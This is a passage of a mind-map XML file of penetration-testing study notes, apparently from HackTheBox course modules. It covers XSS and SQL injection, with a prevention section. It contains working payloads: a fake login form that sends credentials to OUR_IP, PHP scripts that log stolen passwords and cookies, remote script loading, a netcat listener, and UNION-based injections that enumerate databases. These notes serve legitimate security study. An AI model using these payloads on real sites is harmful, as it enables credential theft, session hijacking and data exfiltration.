<node TEXT="Base64" ID="ID_26577853" CREATED="1795061824310" MODIFIED="1795061825823">
<node TEXT="only contain alpha-numeric characters and padding using = characters" ID="ID_516875899" CREATED="1795061850783" MODIFIED="1795061862947"/>
<node TEXT="encode" ID="ID_549960152" CREATED="1795061876976" MODIFIED="1795061879431">
<node TEXT="echo https://www.hackthebox.eu/ | base64" ID="ID_1528328272" CREATED="1795061879612" MODIFIED="1795061880784"/>
</node>
<node TEXT="decode" ID="ID_1256466560" CREATED="1795061890404" MODIFIED="1795061897409">
<node TEXT="echo aHR0cHM6Ly93d3cuaGFja3RoZWJveC5ldS8K | base64 -d" ID="ID_1671636021" CREATED="1795061892617" MODIFIED="1795061906039"/>
</node>
</node>
<node TEXT="Hex" ID="ID_694567451" CREATED="1795061992346" MODIFIED="1795061993117">
<node TEXT="encode" ID="ID_474897669" CREATED="1795062007241" MODIFIED="1795062011395">
<node TEXT="echo https://www.hackthebox.eu/ | xxd -p" ID="ID_1822365281" CREATED="1795062012738" MODIFIED="1795062014249"/>
</node>
<node TEXT="decode" ID="ID_656004899" CREATED="1795062026739" MODIFIED="1795062028148">
<node TEXT="echo 68747470733a2f2f7777772e6861636b746865626f782e65752f0a | xxd -p -r" ID="ID_1557216262" CREATED="1795062028610" MODIFIED="1795062029891"/>
</node>
</node>
<node TEXT="Rot13" ID="ID_74554578" CREATED="1795062047229" MODIFIED="1795062149332">
<node TEXT="encode" ID="ID_1775943795" CREATED="1795062149620" MODIFIED="1795062151753">
<node TEXT="echo https://www.hackthebox.eu/ | tr &apos;A-Za-z&apos; &apos;N-ZA-Mn-za-m&apos;" ID="ID_1467060963" CREATED="1795062152077" MODIFIED="1795062153466"/>
</node>
<node TEXT="decode" ID="ID_1021734829" CREATED="1795062168740" MODIFIED="1795062170182">
<node TEXT="echo uggcf://jjj.unpxgurobk.rh/ | tr &apos;A-Za-z&apos; &apos;N-ZA-Mn-za-m&apos;" ID="ID_94344903" CREATED="1795062170454" MODIFIED="1795062171292"/>
</node>
</node>
<node TEXT="https://www.boxentriq.com/code-breaking/cipher-identifier" ID="ID_1983519856" CREATED="1795062218222" MODIFIED="1795062219255"/>
</node>
</node>
<node TEXT="XSS" FOLDED="true" POSITION="bottom_or_right" ID="ID_353795088" CREATED="1795075470493" MODIFIED="1795075481646">
<edge COLOR="#ff00ff"/>
<node TEXT="Types" ID="ID_1411466369" CREATED="1795077100226" MODIFIED="1795077101947">
<node TEXT="Stored (Persistent) XSS" ID="ID_1236603136" CREATED="1795077103027" MODIFIED="1795077104060">
<node TEXT="user input is stored on the back-end database and then displayed upon retrieval (e.g., posts or comments)" ID="ID_1631829301" CREATED="1795077114830" MODIFIED="1795077170036">
<node TEXT="&lt;script&gt;alert(window.origin)&lt;/script&gt;" ID="ID_1565193407" CREATED="1795139435256" MODIFIED="1795139436740"/>
<node TEXT="&lt;plaintext&gt;" ID="ID_1957619617" CREATED="1795139437127" MODIFIED="1795139442610"/>
<node TEXT="&lt;script&gt;print()&lt;/script&gt;" ID="ID_1301242677" CREATED="1795139442951" MODIFIED="1795139452536"/>
</node>
</node>
<node TEXT="Reflected (Non-Persistent) XSS" ID="ID_447387914" CREATED="1795077127667" MODIFIED="1795077128304">
<node TEXT="user input is displayed on the page after being processed by the backend server, but without being stored (e.g., search result or error message)" ID="ID_1095595817" CREATED="1795077180070" MODIFIED="1795077181149"/>
</node>
<node TEXT="DOM-based XSS" ID="ID_1239687374" CREATED="1795077287336" MODIFIED="1795077289549">
<node TEXT="user input is directly shown in the browser and is completely processed on the client-side, without reaching the back-end server (e.g., through client-side HTTP parameters or anchor tags)" ID="ID_703680639" CREATED="1795077300338" MODIFIED="1795077301238">
<node TEXT="URL using a hashtag # for the item added means that this is a client-side parameter that is completely processed on the browser." ID="ID_1225945681" CREATED="1795141141919" MODIFIED="1795141159526"/>
<node TEXT="commonly used JavaScript functions to write to DOM objects" ID="ID_1714208951" CREATED="1795141796688" MODIFIED="1795141798696">
<node TEXT="document.write()" ID="ID_515681761" CREATED="1795141803673" MODIFIED="1795141810073"/>
<node TEXT="DOM.innerHTML" ID="ID_51668787" CREATED="1795141815178" MODIFIED="1795141820699">
<node TEXT="innerHTML function does not allow the use of the &lt;script&gt; tags" ID="ID_1911467867" CREATED="1795142099033" MODIFIED="1795142101072"/>
<node TEXT="Use &lt;img src=&quot;&quot; onerror=alert(window.origin)&gt; instead" ID="ID_588770265" CREATED="1795142119151" MODIFIED="1795142124958"/>
</node>
<node TEXT="DOM.outerHTML" ID="ID_663461475" CREATED="1795141821077" MODIFIED="1795141826131"/>
</node>
<node TEXT="jQuery library functions that write to DOM objects" ID="ID_187695502" CREATED="1795141852497" MODIFIED="1795141872171">
<node TEXT="add()" ID="ID_855817851" CREATED="1795141873824" MODIFIED="1795141875803"/>
<node TEXT="after()" ID="ID_260888748" CREATED="1795141876659" MODIFIED="1795141879984"/>
<node TEXT="append()" ID="ID_1435937322" CREATED="1795141880886" MODIFIED="1795141883623"/>
</node>
</node>
</node>
</node>
<node TEXT="XSS Discovery" ID="ID_1612785397" CREATED="1795144479316" MODIFIED="1795144483050">
<node TEXT="Automated Discovery" ID="ID_908706556" CREATED="1795144510778" MODIFIED="1795144578268">
<node TEXT="https://github.com/s0md3v/XSStrike" ID="ID_32926897" CREATED="1795144585718" MODIFIED="1795144587173">
<node TEXT="" ID="ID_778919686" CREATED="1795144639147" MODIFIED="1795144647468">
<hook URI="Screenshot%202026-11-20%20101707.png" SIZE="0.56980056" NAME="ExternalObject"/>
</node>
<node TEXT="python xsstrike.py -u &quot;http://SERVER_IP:PORT/index.php?task=test&quot;" ID="ID_1646526492" CREATED="1795146269098" MODIFIED="1795146270829"/>
</node>
<node TEXT="https://github.com/rajeshmajumdar/BruteXSS" ID="ID_282187556" CREATED="1795144596390" MODIFIED="1795144598080"/>
<node TEXT="https://github.com/epsylon/xsser" ID="ID_1071608501" CREATED="1795144606114" MODIFIED="1795144607647"/>
</node>
<node TEXT="Manual Discovery" ID="ID_490371231" CREATED="1795146568409" MODIFIED="1795146583798">
<node TEXT="Note: XSS can be injected into any input in the HTML page, which is not exclusive to HTML input fields, but may also be in HTTP headers like the Cookie or User-Agent (i.e., when their values are displayed on the page)" ID="ID_1304393793" CREATED="1795146724706" MODIFIED="1795146726344"/>
</node>
</node>
<node TEXT="Defacing" ID="ID_159690294" CREATED="1795147642781" MODIFIED="1795147643939">
<node TEXT="Defacement Elements" ID="ID_237347787" CREATED="1795148054022" MODIFIED="1795148055508">
<node TEXT="Background Color document.body.style.background" ID="ID_166695840" CREATED="1795148066720" MODIFIED="1795148067888"/>
<node TEXT="Background document.body.background" ID="ID_720473350" CREATED="1795148075473" MODIFIED="1795148076102"/>
<node TEXT="Page Title document.title" ID="ID_687599561" CREATED="1795148083859" MODIFIED="1795148084401"/>
<node TEXT="Page Text DOM.innerHTML" ID="ID_495414599" CREATED="1795148091454" MODIFIED="1795148092925">
<node TEXT="document.getElementById(&quot;todo&quot;).innerHTML = &quot;New Text&quot;" ID="ID_24850475" CREATED="1795148149167" MODIFIED="1795148150513"/>
<node TEXT="document.getElementsByTagName(&apos;body&apos;)[0].innerHTML = &quot;New Text&quot;" ID="ID_919327788" CREATED="1795148256693" MODIFIED="1795148257695"/>
</node>
<node TEXT="jQuery" ID="ID_1807925791" CREATED="1795148189121" MODIFIED="1795148192600">
<node TEXT="$(&quot;#todo&quot;).html(&apos;New Text&apos;);" ID="ID_127030897" CREATED="1795148192811" MODIFIED="1795148193694"/>
</node>
</node>
</node>
<node TEXT="Phising example" ID="ID_246373895" CREATED="1795149642370" MODIFIED="1795149648071">
<node TEXT="document.write(&apos;&lt;h3&gt;Please login to continue&lt;/h3&gt;&lt;form action=http://OUR_IP&gt;&lt;input type=&quot;username&quot; name=&quot;username&quot; placeholder=&quot;Username&quot;&gt;&lt;input type=&quot;password&quot; name=&quot;password&quot; placeholder=&quot;Password&quot;&gt;&lt;input type=&quot;submit&quot; name=&quot;submit&quot; value=&quot;Login&quot;&gt;&lt;/form&gt;&apos;);document.getElementById(&apos;urlform&apos;).remove();" ID="ID_293979426" CREATED="1795149648577" MODIFIED="1795149676513">
<node TEXT="vừa thêm form, vừa xóa một phần file html hiện tại đi" ID="ID_1449220139" CREATED="1795149678948" MODIFIED="1795149698921"/>
</node>
<node TEXT="...PAYLOAD... &lt;!--" ID="ID_1701107281" CREATED="1795149709931" MODIFIED="1795149711611">
<node TEXT="Bỏ phần thừa đằng sau" ID="ID_1750990696" CREATED="1795149712208" MODIFIED="1795149718683"/>
</node>
<node TEXT="sudo nc -lvnp 80" ID="ID_1969311353" CREATED="1795149824949" MODIFIED="1795149825953"/>
<node TEXT="Viết file trả về để làm người dùng truy cập vào web thật sau khi đăng nhập trên portal giả" ID="ID_1157524764" CREATED="1795150977550" MODIFIED="1795151105340">
<node TEXT="" ID="ID_1456129154" CREATED="1795151031079" MODIFIED="1795151063535">
<hook URI="Screenshot%202026-11-20%20120250.png" SIZE="0.5194805" NAME="ExternalObject"/>
</node>
<node TEXT="&lt;?php&#xa;if (isset($_GET[&apos;username&apos;]) &amp;&amp; isset($_GET[&apos;password&apos;])) {&#xa;    $file = fopen(&quot;creds.txt&quot;, &quot;a+&quot;);&#xa;    fputs($file, &quot;Username: {$_GET[&apos;username&apos;]} | Password: {$_GET[&apos;password&apos;]}\n&quot;);&#xa;    header(&quot;Location: http://SERVER_IP/phishing/index.php&quot;);&#xa;    fclose($file);&#xa;    exit();&#xa;}&#xa;?&gt;" ID="ID_458283794" CREATED="1795153147137" MODIFIED="1795153148237"/>
</node>
</node>
<node TEXT="Session Hijacking" ID="ID_1328808137" CREATED="1795154919093" MODIFIED="1795154921151">
<node TEXT="Blind XSS" ID="ID_1923576689" CREATED="1795250786465" MODIFIED="1795250788150">
<node TEXT="Loading a Remote Script" ID="ID_1841890908" CREATED="1795250798546" MODIFIED="1795250799655">
<node TEXT="&lt;script src=&quot;http://OUR_IP/script.js&quot;&gt;&lt;/script&gt;" ID="ID_1407052276" CREATED="1795250806482" MODIFIED="1795250808215">
<node TEXT="&quot;&gt;&lt;script src=http://OUR_IP/script.js&gt;&lt;/script&gt;" ID="ID_640649892" CREATED="1795510424044" MODIFIED="1795510443375"/>
</node>
<node TEXT="Thử &lt;script src=&quot;http://OUR_IP/fullname&quot;&gt;&lt;/script&gt;, nếu remote gọi tức là có thể thay bằng file js được (dùng fullname để biết đc đây là XSS của full name input)" ID="ID_1055870521" CREATED="1795251322059" MODIFIED="1795255749275"/>
</node>
</node>
<node TEXT="Session Hijacking" ID="ID_1797235298" CREATED="1795503997777" MODIFIED="1795503999169">
<node TEXT="" ID="ID_847308953" CREATED="1795504013499" MODIFIED="1795504078646">
<hook URI="Screenshot%202026-11-24%20140714.png" SIZE="1.0" NAME="ExternalObject"/>
<node TEXT="for JS" ID="ID_1814030928" CREATED="1795508413724" MODIFIED="1795508417143"/>
</node>
<node TEXT="&lt;?php&#xa;if (isset($_GET[&apos;c&apos;])) {&#xa;    $list = explode(&quot;;&quot;, $_GET[&apos;c&apos;]);&#xa;    foreach ($list as $key =&gt; $value) {&#xa;        $cookie = urldecode($value);&#xa;        $file = fopen(&quot;cookies.txt&quot;, &quot;a+&quot;);&#xa;        fputs($file, &quot;Victim IP: {$_SERVER[&apos;REMOTE_ADDR&apos;]} | Cookie: {$cookie}\n&quot;);&#xa;        fclose($file);&#xa;    }&#xa;}&#xa;?&gt;" ID="ID_1331973746" CREATED="1795504202330" MODIFIED="1795504203830">
<node TEXT="for php" ID="ID_1648200655" CREATED="1795508402749" MODIFIED="1795508408583"/>
</node>
</node>
</node>
<node TEXT="XSS Prevention" ID="ID_1104996153" CREATED="1795511613664" MODIFIED="1795511615139">
<node TEXT="Front-end" ID="ID_933790424" CREATED="1795512655520" MODIFIED="1795512656932">
<node TEXT="Email check" ID="ID_1974261318" CREATED="1795512693337" MODIFIED="1795512698075">
<node TEXT="function validateEmail(email) {&#xa;    const re = /^(([^&lt;&gt;()[\]\\.,;:\s@\&quot;]+(\.[^&lt;&gt;()[\]\\.,;:\s@\&quot;]+)*)|(\&quot;.+\&quot;))@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\])|(([a-zA-Z\-0-9]+\.)+[a-zA-Z]{2,}))$/;&#xa;    return re.test($(&quot;#login input[name=email]&quot;).val());&#xa;}" ID="ID_1105095143" CREATED="1795512698321" MODIFIED="1795512699324"/>
</node>
<node TEXT="Input Sanitization" ID="ID_859279502" CREATED="1795512716065" MODIFIED="1795512716972">
<node TEXT=" DOMPurify JavaScript library" ID="ID_1223111016" CREATED="1795514744434" MODIFIED="1795514746036">
<node TEXT="&lt;script type=&quot;text/javascript&quot; src=&quot;dist/purify.min.js&quot;&gt;&lt;/script&gt;&#xa;let clean = DOMPurify.sanitize( dirty );" ID="ID_896275897" CREATED="1795514758233" MODIFIED="1795514759708"/>
</node>
</node>
<node TEXT="never use user input directly within certain HTML tags like: JavaScript , CSS, Tag/Attribute Fields, HTML Comments" ID="ID_1765351256" CREATED="1795516933858" MODIFIED="1795516973228">
<node TEXT="avoid using functions that allow changing raw text of HTML fields," ID="ID_994292785" CREATED="1795517014410" MODIFIED="1795517022781">
<node TEXT="JS" ID="ID_1657778797" CREATED="1795517024993" MODIFIED="1795517029324">
<node TEXT="DOM.innerHTML&#xa;DOM.outerHTML&#xa;document.write()&#xa;document.writeln()&#xa;document.domain" ID="ID_167167966" CREATED="1795517046130" MODIFIED="1795517050213"/>
</node>
<node TEXT="JQuery" ID="ID_1901412611" CREATED="1795517029538" MODIFIED="1795517035421">
<node TEXT="html()&#xa;parseHTML()&#xa;add()&#xa;append()&#xa;prepend()&#xa;after()&#xa;insertAfter()&#xa;before()&#xa;insertBefore()&#xa;replaceAll()&#xa;replaceWith()" ID="ID_1761913341" CREATED="1795517061338" MODIFIED="1795517062901"/>
</node>
</node>
</node>
</node>
<node TEXT="Back-end" ID="ID_635059781" CREATED="1795517122713" MODIFIED="1795517124253">
<node TEXT="Input Validation" ID="ID_89222042" CREATED="1795571243222" MODIFIED="1795571245073">
<node TEXT="if (filter_var($_GET[&apos;email&apos;], FILTER_VALIDATE_EMAIL)) {&#xa;    // do task&#xa;} else {&#xa;    // reject input - do not display it&#xa;}" ID="ID_1986116713" CREATED="1795571330076" MODIFIED="1795571331725"/>
</node>
<node TEXT="Input Sanitization" ID="ID_245863226" CREATED="1795571344995" MODIFIED="1795571346248">
<node TEXT="use the addslashes function to sanitize user input by escaping special characters with a backslash" ID="ID_1042111268" CREATED="1795571473498" MODIFIED="1795571474879">
<node TEXT="addslashes($_GET[&apos;email&apos;])" ID="ID_1556801608" CREATED="1795571480582" MODIFIED="1795571482047"/>
</node>
<node TEXT="import DOMPurify from &apos;dompurify&apos;;&#xa;var clean = DOMPurify.sanitize(dirty);" ID="ID_493715633" CREATED="1795571507300" MODIFIED="1795571510047"/>
</node>
<node TEXT="Output HTML Encoding" ID="ID_970969758" CREATED="1795571647526" MODIFIED="1795571649513">
<node TEXT="PHP" ID="ID_1971081406" CREATED="1795571676536" MODIFIED="1795571679422">
<node TEXT="htmlspecialchars / htmlentities" ID="ID_946986026" CREATED="1795571682396" MODIFIED="1795571691080">
<node TEXT="htmlentities($_GET[&apos;email&apos;]);" ID="ID_941177070" CREATED="1795571698083" MODIFIED="1795571699159"/>
</node>
</node>
<node TEXT="NodeJS" ID="ID_1497438429" CREATED="1795571733042" MODIFIED="1795571735265">
<node TEXT="import encode from &apos;html-entities&apos;;&#xa;encode(&apos;&lt;&apos;); // -&gt; &apos;&amp;lt;&apos;" ID="ID_1136075363" CREATED="1795571735831" MODIFIED="1795571736537"/>
</node>
</node>
<node TEXT="Server Configuration" ID="ID_928973886" CREATED="1795571754449" MODIFIED="1795571755041">
<node TEXT="Using HTTPS across the entire domain." ID="ID_450738035" CREATED="1795571761766" MODIFIED="1795571763235"/>
<node TEXT="Using XSS prevention headers." ID="ID_361689347" CREATED="1795571769202" MODIFIED="1795571770420"/>
<node TEXT="Using the appropriate Content-Type for the page, like X-Content-Type-Options=nosniff" ID="ID_1937939566" CREATED="1795571779113" MODIFIED="1795571780617"/>
<node TEXT="Using Content-Security-Policy options, like script-src &apos;self&apos;, which only allows locally hosted scripts" ID="ID_337706381" CREATED="1795571788743" MODIFIED="1795571790460"/>
<node TEXT="Using the HttpOnly and Secure cookie flags to prevent JavaScript from reading cookies and only transport them over HTTPS" ID="ID_1661176746" CREATED="1795571799137" MODIFIED="1795571799766"/>
</node>
</node>
</node>
</node>
<node TEXT="SQL Injection" FOLDED="true" POSITION="bottom_or_right" ID="ID_668158015" CREATED="1795573642380" MODIFIED="1795573653123">
<edge COLOR="#00ffff"/>
<node TEXT="MySQL" ID="ID_1709717585" CREATED="1795659122265" MODIFIED="1795659124062">
<node TEXT="login" ID="ID_1089679921" CREATED="1795659173064" MODIFIED="1795659181182">
<node TEXT="mysql -u root -p" ID="ID_391162661" CREATED="1795659181520" MODIFIED="1795659182851"/>
<node TEXT="mysql -u root -p&lt;password&gt;" ID="ID_833002543" CREATED="1795659197468" MODIFIED="1795659198140"/>
<node TEXT="remote host" ID="ID_320661168" CREATED="1795659693125" MODIFIED="1795659695715">
<node TEXT="mysql -u root -h docker.hackthebox.eu -P 3306 -p" ID="ID_1682465334" CREATED="1795659696189" MODIFIED="1795659697209"/>
</node>
</node>
<node TEXT="creating a DB" ID="ID_376632125" CREATED="1795659786477" MODIFIED="1795659792453">
<node TEXT="CREATE DATABASE users;" ID="ID_58071773" CREATED="1795668830343" MODIFIED="1795668831849"/>
<node TEXT="CREATE TABLE logins (&#xa;    id INT NOT NULL AUTO_INCREMENT,&#xa;    username VARCHAR(100) UNIQUE NOT NULL,&#xa;    password VARCHAR(100) NOT NULL,&#xa;    date_of_joining DATETIME DEFAULT NOW(),&#xa;    PRIMARY KEY (id)&#xa;    );" ID="ID_488020131" CREATED="1795668973579" MODIFIED="1795669492435"/>
<node TEXT="https://dev.mysql.com/doc/refman/8.0/en/data-types.html" ID="ID_280263204" CREATED="1795668959319" MODIFIED="1795668964853"/>
</node>
<node TEXT="show DB" ID="ID_1023934684" CREATED="1795668846516" MODIFIED="1795668849553">
<node TEXT="SHOW DATABASES;" ID="ID_226710916" CREATED="1795668849985" MODIFIED="1795668850951"/>
</node>
<node TEXT="use DB" ID="ID_1928564033" CREATED="1795669056819" MODIFIED="1795669078591">
<node TEXT="USE users;" ID="ID_1352501188" CREATED="1795669069121" MODIFIED="1795669069972"/>
</node>
<node TEXT="show table" ID="ID_580258320" CREATED="1795669092188" MODIFIED="1795669100827">
<node TEXT="SHOW TABLES;" ID="ID_871642367" CREATED="1795669101139" MODIFIED="1795669102093"/>
</node>
<node TEXT="list table structure" ID="ID_1828857084" CREATED="1795669121770" MODIFIED="1795669126722">
<node TEXT="DESCRIBE logins;" ID="ID_1245876611" CREATED="1795669126942" MODIFIED="1795669127759"/>
</node>
<node TEXT="SQL Statements" ID="ID_1167763824" CREATED="1795682086383" MODIFIED="1795682087392">
<node TEXT="INSERT Statement" ID="ID_857264884" CREATED="1795682098036" MODIFIED="1795682099095">
<node TEXT="INSERT INTO logins(username, password) VALUES (&apos;john&apos;, &apos;john123!&apos;), (&apos;tom&apos;, &apos;tom123!&apos;);" ID="ID_1032442727" CREATED="1795682106706" MODIFIED="1795682108468"/>
</node>
<node TEXT="SELECT Statement" ID="ID_1786651464" CREATED="1795683336801" MODIFIED="1795683337543"/>
<node TEXT="DROP Statement (table/database)" ID="ID_1137257618" CREATED="1795683360864" MODIFIED="1795683367570">
<node TEXT="DROP TABLE logins;" ID="ID_689429139" CREATED="1795683378929" MODIFIED="1795683380194"/>
</node>
<node TEXT="ALTER Statement (change the name of any table and any of its fields)" ID="ID_14030602" CREATED="1795683396980" MODIFIED="1795683410950">
<node TEXT="ALTER TABLE logins ADD newColumn INT;" ID="ID_776840785" CREATED="1795683431358" MODIFIED="1795683432977"/>
<node TEXT="ALTER TABLE logins RENAME COLUMN newColumn TO newerColumn;" ID="ID_1158261930" CREATED="1795683448260" MODIFIED="1795683448885"/>
<node TEXT="ALTER TABLE logins MODIFY newerColumn DATE;" ID="ID_371442139" CREATED="1795683466391" MODIFIED="1795683467199">
<node TEXT="change datatype" ID="ID_1685195661" CREATED="1795683467636" MODIFIED="1795683475320"/>
</node>
<node TEXT="ALTER TABLE logins DROP newerColumn;" ID="ID_377417511" CREATED="1795683503127" MODIFIED="1795683504156">
<node TEXT="drop a column" ID="ID_943768524" CREATED="1795683504646" MODIFIED="1795683509651"/>
</node>
</node>
<node TEXT="UPDATE Statement" ID="ID_759686535" CREATED="1795683528456" MODIFIED="1795683529592">
<node TEXT="UPDATE table_name SET column1=newvalue1, column2=newvalue2, ... WHERE &lt;condition&gt;;" ID="ID_420416592" CREATED="1795683668259" MODIFIED="1795683669228"/>
<node TEXT="UPDATE logins SET password = &apos;change_password&apos; WHERE id &gt; 1;" ID="ID_1565972465" CREATED="1795683699584" MODIFIED="1795683700195"/>
</node>
<node TEXT="ORDER BY" ID="ID_308578788" CREATED="1795745691306" MODIFIED="1795745694090">
<node TEXT="SELECT * FROM logins ORDER BY password DESC, id ASC;" ID="ID_1241741514" CREATED="1795745752565" MODIFIED="1795745753688"/>
</node>
<node TEXT="LIMIT" ID="ID_1364323214" CREATED="1795745695034" MODIFIED="1795745697903"/>
<node TEXT="LIKE" ID="ID_351487329" CREATED="1795746201321" MODIFIED="1795746203065">
<node TEXT="SELECT * FROM logins WHERE username LIKE &apos;admin%&apos;;" ID="ID_1177785676" CREATED="1795746203415" MODIFIED="1795746204527"/>
<node TEXT="SELECT * FROM logins WHERE username like &apos;___&apos;;" ID="ID_673399921" CREATED="1795746214982" MODIFIED="1795746215424">
<node TEXT="_ symbol is used to match exactly one character" ID="ID_1185887967" CREATED="1795746228695" MODIFIED="1795746230518"/>
</node>
</node>
</node>
</node>
<node TEXT="" ID="ID_650516097" CREATED="1795748109266" MODIFIED="1795748124262">
<hook URI="types_of_sqli.jpg" SIZE="0.2880461" NAME="ExternalObject"/>
</node>
<node TEXT="Subverting Query Logic" ID="ID_675335564" CREATED="1795748797938" MODIFIED="1795748799646">
<node TEXT="SQLi Discovery" ID="ID_1947381483" CREATED="1795749063419" MODIFIED="1795749064929">
<node TEXT="Payload&#x9;URL Encoded&#xa;&apos;&#x9;%27&#xa;&quot;&#x9;%22&#xa;#&#x9;%23&#xa;;&#x9;%3B&#xa;)&#x9;%29" ID="ID_306141806" CREATED="1795749189928" MODIFIED="1795749192306"/>
</node>
<node TEXT="OR Injection" ID="ID_1762175464" CREATED="1795749429980" MODIFIED="1795749432002">
<node TEXT="AND operator would be evaluated before the OR operator." ID="ID_159308352" CREATED="1795749676961" MODIFIED="1795749678307"/>
<node TEXT="admin&apos; or &apos;1&apos;=&apos;1" ID="ID_1531017778" CREATED="1795749814718" MODIFIED="1795749815241">
<node TEXT="SELECT * FROM logins WHERE username=&apos;admin&apos; or &apos;1&apos;=&apos;1&apos; AND password = &apos;something&apos;;" ID="ID_905147399" CREATED="1795749820402" MODIFIED="1795749822480"/>
</node>
<node TEXT="SELECT * FROM logins WHERE username=&apos;notAdmin&apos; or &apos;1&apos;=&apos;1&apos; AND password = &apos;something&apos; or &apos;1&apos;=&apos;1&apos;;" ID="ID_1393183608" CREATED="1795750008571" MODIFIED="1795750016798"/>
</node>
<node TEXT="Using Comments" ID="ID_1434476055" CREATED="1795754620227" MODIFIED="1795754621568">
<node TEXT=" two types of line comments with MySQL: -- and #" ID="ID_533754315" CREATED="1795754650739" MODIFIED="1795754657295"/>
<node TEXT="Note: In SQL, using two dashes only is not enough to start a comment. So, there has to be an empty space after them, so the comment starts with (-- ), with a space at the end. This is sometimes URL encoded as (--+), as spaces in URLs are encoded as (+)" ID="ID_881055930" CREATED="1795754757772" MODIFIED="1795754758299"/>
<node TEXT="SELECT * FROM logins WHERE username=&apos;admin&apos;-- &apos; AND password = &apos;something&apos;;" ID="ID_1440445648" CREATED="1795754789437" MODIFIED="1795754789858"/>
<node TEXT="SELECT * FROM logins WHERE (username=&apos;admin&apos;)-- &apos; AND id &gt; 1) AND password &apos;437b930db84b8079c2dd804a71936b5f&apos;;" ID="ID_1583443210" CREATED="1795754969545" MODIFIED="1795754970007"/>
</node>
<node TEXT="Union Clause" ID="ID_514544907" CREATED="1795755429478" MODIFIED="1795755431091">
<node TEXT="When filling other columns with junk data, we must ensure that the data type matches the columns data type" ID="ID_1457095183" CREATED="1795763563714" MODIFIED="1795763565104"/>
<node TEXT="For advanced SQL injection, simply use &apos;NULL&apos; to fill other columns, as &apos;NULL&apos; fits all data types" ID="ID_1339908621" CREATED="1795763575980" MODIFIED="1795763584764"/>
<node TEXT="SELECT * from products where product_id = &apos;1&apos; UNION SELECT username, 2, 3, 4 from passwords-- &apos;" ID="ID_1481628682" CREATED="1795763618721" MODIFIED="1795763745953"/>
<node TEXT="Detect number of columns" ID="ID_173195323" CREATED="1795764968407" MODIFIED="1795764969283">
<node TEXT="Using ORDER BY" ID="ID_1286978614" CREATED="1795764980643" MODIFIED="1795764982050">
<node TEXT=" inject a query that sorts the results by a column we specified until we get an error saying the column specified does not exist" ID="ID_668086631" CREATED="1795765091077" MODIFIED="1795765109723"/>
<node TEXT=" &apos; order by 1-- -" ID="ID_291866693" CREATED="1795765301739" MODIFIED="1795765316221"/>
</node>
<node TEXT="Using UNION" ID="ID_846015664" CREATED="1795764996262" MODIFIED="1795764997988">
<node TEXT="always gives an error until we get a success" ID="ID_110222668" CREATED="1795765666324" MODIFIED="1795765667514"/>
<node TEXT="cn&apos; UNION select 1,2,3,4-- -" ID="ID_1522856278" CREATED="1795765682861" MODIFIED="1795765683479"/>
<node TEXT="cn&apos; UNION select 1,@@version,3,4-- -" ID="ID_1011016769" CREATED="1795768269010" MODIFIED="1795768269586"/>
<node TEXT="We cannot place our injection at the beginning, or its output will not be printed" ID="ID_1347619595" CREATED="1795768239565" MODIFIED="1795768241441"/>
</node>
</node>
</node>
</node>
<node TEXT="Database Enumeration" ID="ID_990679142" CREATED="1795770458094" MODIFIED="1795770459521">
<node TEXT="MySQL Fingerprinting" ID="ID_793073062" CREATED="1795858703430" MODIFIED="1795858705567">
<node TEXT="Apache or Nginx =&gt; the DBMS is likely MySQL" ID="ID_285160246" CREATED="1795945568810" MODIFIED="1795945588083"/>
<node TEXT="IIS =&gt; likely to be MSSQL" ID="ID_904591511" CREATED="1795945629298" MODIFIED="1795945637408"/>
<node TEXT="MySQL" ID="ID_468254946" CREATED="1795945747055" MODIFIED="1795945747869">
<node TEXT="SELECT @@version" ID="ID_31691961" CREATED="1795945755895" MODIFIED="1795945757823">
<node TEXT="When we have full query output" ID="ID_1183477860" CREATED="1795949655547" MODIFIED="1795949657367">
<node TEXT="Expected Output: MySQL Version &apos;i.e. 10.3.22-MariaDB-1ubuntu1&apos;" ID="ID_1103579163" CREATED="1795949694009" MODIFIED="1795949705534"/>
</node>
</node>
<node TEXT="SELECT POW(1,1)" ID="ID_600560579" CREATED="1795945764079" MODIFIED="1795945765388">
<node TEXT="When we only have numeric output" ID="ID_1444227630" CREATED="1795949663666" MODIFIED="1795949665606">
<node TEXT="Expected Output: 1" ID="ID_502421652" CREATED="1795949733146" MODIFIED="1795949736766"/>
</node>
</node>
<node TEXT="SELECT SLEEP(5)" ID="ID_504211505" CREATED="1795945773967" MODIFIED="1795945775499">
<node TEXT="Blind/No Output" ID="ID_973242167" CREATED="1795949675210" MODIFIED="1795949676598">
<node TEXT="Expected Output: Delays page response for 5 seconds and returns 0" ID="ID_870475831" CREATED="1795949770426" MODIFIED="1795949786099"/>
</node>
</node>
</node>
</node>
<node TEXT="INFORMATION_SCHEMA Database" ID="ID_1435541726" CREATED="1796007327721" MODIFIED="1796007328837">
<node TEXT="reference a table present in another DB" ID="ID_1472323856" CREATED="1796009769023" MODIFIED="1796009769537">
<node TEXT="SELECT * FROM my_database.users;" ID="ID_669798996" CREATED="1796009777110" MODIFIED="1796009778263"/>
</node>
<node TEXT="table SCHEMATA" ID="ID_821829862" CREATED="1796010170732" MODIFIED="1796010171789">
<node TEXT=" contains information about all databases on the server" ID="ID_753590705" CREATED="1796010261756" MODIFIED="1796010263224"/>
<node TEXT="SELECT SCHEMA_NAME FROM INFORMATION_SCHEMA.SCHEMATA;" ID="ID_40044380" CREATED="1796010287688" MODIFIED="1796010288847"/>
<node TEXT="cn&apos; UNION select 1,schema_name,3,4 from INFORMATION_SCHEMA.SCHEMATA-- -" ID="ID_1839237736" CREATED="1796010371628" MODIFIED="1796010372244"/>
</node>
<node TEXT=" find out which database the web application is running" ID="ID_235762042" CREATED="1796010550500" MODIFIED="1796010552926">
<node TEXT="cn&apos; UNION select 1,database(),2,3-- -" ID="ID_275759402" CREATED="1796010560252" MODIFIED="1796010561275"/>
</node>
<node TEXT="TABLES table" ID="ID_1924694028" CREATED="1796010771214" MODIFIED="1796010771960">
<node TEXT="cn&apos; UNION select 1,TABLE_NAME,TABLE_SCHEMA,4 from INFORMATION_SCHEMA.TABLES where table_schema=&apos;dev&apos;-- -" ID="ID_803416207" CREATED="1796010827155" MODIFIED="1796010828417"/>
</node>
<node TEXT="COLUMNS table" ID="ID_265263669" CREATED="1796010885608" MODIFIED="1796010887241">
<node TEXT="cn&apos; UNION select 1,COLUMN_NAME,TABLE_NAME,TABLE_SCHEMA from INFORMATION_SCHEMA.COLUMNS where table_name=&apos;credentials&apos;-- -" ID="ID_364574420" CREATED="1796011460886" MODIFIED="1796011462257"/>
</node>
<node TEXT="dump data" ID="ID_564161413" CREATED="1796011493569" MODIFIED="1796011495261">
